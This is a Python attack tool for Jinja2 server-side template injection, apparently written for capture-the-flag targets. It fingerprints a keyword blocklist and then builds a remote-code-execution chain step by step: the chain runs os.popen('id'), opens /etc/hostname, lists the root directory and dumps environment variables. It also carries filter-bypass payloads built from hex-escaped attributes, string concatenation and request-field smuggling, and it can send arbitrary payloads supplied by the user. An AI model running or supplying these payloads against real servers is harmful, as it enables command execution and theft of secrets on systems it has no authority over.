#!/usr/bin/env python3
"""Jinja2 SSTI behind a blocklist: find WHAT is blocked, WHERE the chain breaks, then try payloads.
Works for reflected output and for stored output (notice board / comments): give --view.

    # 1. which words/chars does the filter react to?   (default mode)
    python ssti_filter_probe.py http://t/post --data "message=FUZZ" --view http://t/
    # 2. build the RCE chain one attribute at a time; the first FAIL is what to bypass
    python ssti_filter_probe.py http://t/post --data "message=FUZZ" --view http://t/ --chain
    # 3. send your own payload(s) and print what rendered
    python ssti_filter_probe.py http://t/post --data "message=FUZZ&x=__globals__" --view http://t/ \
        -p "{{ (lipsum|attr(request.form.x)).os.listdir('/') }}"

Every probe is wrapped in unique markers (Z1234Q ... Q1234Z) so its output is found on a page
full of other notes. Output is HTML-unescaped (twice: boards often escape already-escaped output).
Plain text cannot make Jinja2 fail, so a plain word that comes back "missing"/"render failed" is
the FILTER, not the template engine.
"""
import argparse
import html
import random
import re
from urllib.parse import quote

import requests

TOKENS = ["_", "__", ".", "[", "]", "'", '"', "|", "(", ")", "~", "\\x", "%", "+",
          "attr", "join", "format", "reverse", "replace", "string", "list",
          "request", "config", "self", "lipsum", "cycler", "joiner", "namespace", "url_for",
          "get_flashed_messages", "class", "mro", "base", "subclasses", "init", "globals",
          "getitem", "builtins", "import", "os", "popen", "system", "subprocess", "read", "open",
          "eval", "exec", "listdir", "environ", "getattr", "dict", "print", "set", "for", "if",
          "flag", "cat", "/flag", "etc", "passwd", "base64", "args", "form", "values", "cookies", "headers"]

SYNTAX = [("{{ }}", "{{'ok'}}", "ok"), ("{% %}", "{% if 1 %}ok{% endif %}", "ok"),
          ("{% print %}", "{% print('ok') %}", "ok"), ("{# #}", "o{# c #}k", "ok")]

CHAIN = [
    ("math", "{{7*7}}"),
    ("Flask config?", "{{config.__class__.__name__}}"),
    ("lipsum", "{{lipsum}}"),
    ("lipsum.__globals__", "{{lipsum.__globals__|length}}"),
    ("..os", "{{lipsum.__globals__.os}}"),
    ("..os.popen", "{{lipsum.__globals__.os.popen}}"),
    ("..popen('id')", "{{lipsum.__globals__.os.popen('id')}}"),
    ("..popen('id').read()", "{{lipsum.__globals__.os.popen('id').read()}}"),
    ("..__builtins__", "{{lipsum.__globals__.__builtins__|length}}"),
    ("..open('/etc/hostname')", "{{lipsum.__globals__.__builtins__.open('/etc/hostname').read()}}"),
    ("os.listdir('/')", "{{lipsum.__globals__.os.listdir('/')}}"),
    ("os.environ", "{{lipsum.__globals__.os.environ}}"),
    ("cycler route", "{{cycler.__init__.__globals__.os}}"),
    ("self route", "{{self.__init__.__globals__.__builtins__|length}}"),
    ("attr+hex", "{{(lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')).os}}"),
    ("concat", "{{lipsum.__globals__.os|attr('po'~'pen')}}"),
]


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="where the payload is sent (FUZZ in URL or --data)")
    ap.add_argument("--data", help="POST body, FUZZ = payload; add extra fields for request.form.x tricks")
    ap.add_argument("--view", help="page that shows the rendered result (stored SSTI); default: the response")
    ap.add_argument("--chain", action="store_true", help="build the lipsum→os→popen chain step by step")
    ap.add_argument("-p", "--payload", action="append", default=[], help="payload(s) to send as-is")
    ap.add_argument("--tokens", help="comma-separated words to test instead of the built-in list")
    ap.add_argument("-c", "--cookie")
    ap.add_argument("-H", "--header", action="append", default=[])
    a = ap.parse_args()

    s = requests.Session()
    hdr = dict(h.split(":", 1) for h in a.header)
    hdr = {k.strip(): v.strip() for k, v in hdr.items()}
    if a.cookie:
        hdr["Cookie"] = a.cookie

    def unesc(t):
        for _ in range(3):
            t = html.unescape(t)
        return t

    def send(payload):
        """returns (status, rendered text between markers or None, page text)"""
        n = random.randint(1000, 9999)
        wrapped = f"Z{n}Q{payload}Q{n}Z"
        q = quote(wrapped, safe="")
        if a.data:
            r = s.post(a.url, data=a.data.replace("FUZZ", q), headers={
                **hdr, "Content-Type": "application/x-www-form-urlencoded"}, timeout=20)
        else:
            r = s.get(a.url.replace("FUZZ", q), headers=hdr, timeout=20)
        page = s.get(a.view, headers=hdr, timeout=20) if a.view else r
        text = unesc(page.text)
        m = re.search(rf"Z{n}Q(.*?)Q{n}Z", text, re.S)
        return r.status_code, (m.group(1) if m else None), text

    def show(v, width=150):
        return "MISSING (blocked / stripped whole / render failed)" if v is None else \
            repr(v[:width]) + ("..." if len(v) > width else "")

    st, out, _ = send("hello")
    print(f"[baseline] status {st}: {show(out)}")
    if out is None:
        raise SystemExit("[!] even plain text is not found: check --data/--view (FUZZ placement, cookie)")
    for label, p in [("exception {{1/0}}", "{{1/0}}"), ("undefined {{nope.x.y}}", "{{nope.x.y}}")]:
        st, out, _ = send(p)
        print(f"[how errors look] {label}: status {st}: {show(out)}")

    if a.payload:
        for p in a.payload:
            st, out, _ = send(p)
            print(f"\n> {p}\n  status {st}: {show(out, 2000)}")
            for f in re.findall(r"flag\{[^}]+\}", out or ""):
                print(f"[FLAG] {f}")
        return

    if a.chain:
        print("\n# chain (first FAIL = the piece the filter or the context blocks)")
        for label, p in CHAIN:
            st, out, _ = send(p)
            ok = out is not None and out != "" and "error" not in out.lower()
            print(f"{'OK  ' if ok else 'FAIL'} {label:26} {p}\n       -> {show(out)}")
        return

    print("\n# template syntax")
    for label, p, want in SYNTAX:
        st, out, _ = send(p)
        print(f"{label:14} {'works' if out == want else 'BLOCKED/BROKEN'}  ({show(out)})")
    print("\n# words/chars as PLAIN TEXT (no braces -> a change here is the filter)")
    toks = a.tokens.split(",") if a.tokens else TOKENS
    blocked = []
    for t in toks:
        st, out, _ = send(f"a{t}b")
        if out == f"a{t}b":
            res = "ok"
        elif out is None:
            res = "BLOCKED"
        elif out == "ab":
            res = "STRIPPED"
        else:
            res = f"CHANGED -> {show(out)}"
        if res != "ok":
            blocked.append(t)
        print(f"{t!r:24} {res}")
    print(f"\n[summary] filter reacts to: {blocked or 'nothing in the list'}")
    print("next: --chain, then rebuild the blocked pieces (05-injection/ssti.md 'Blocklist bypass')")


if __name__ == "__main__":
    main()
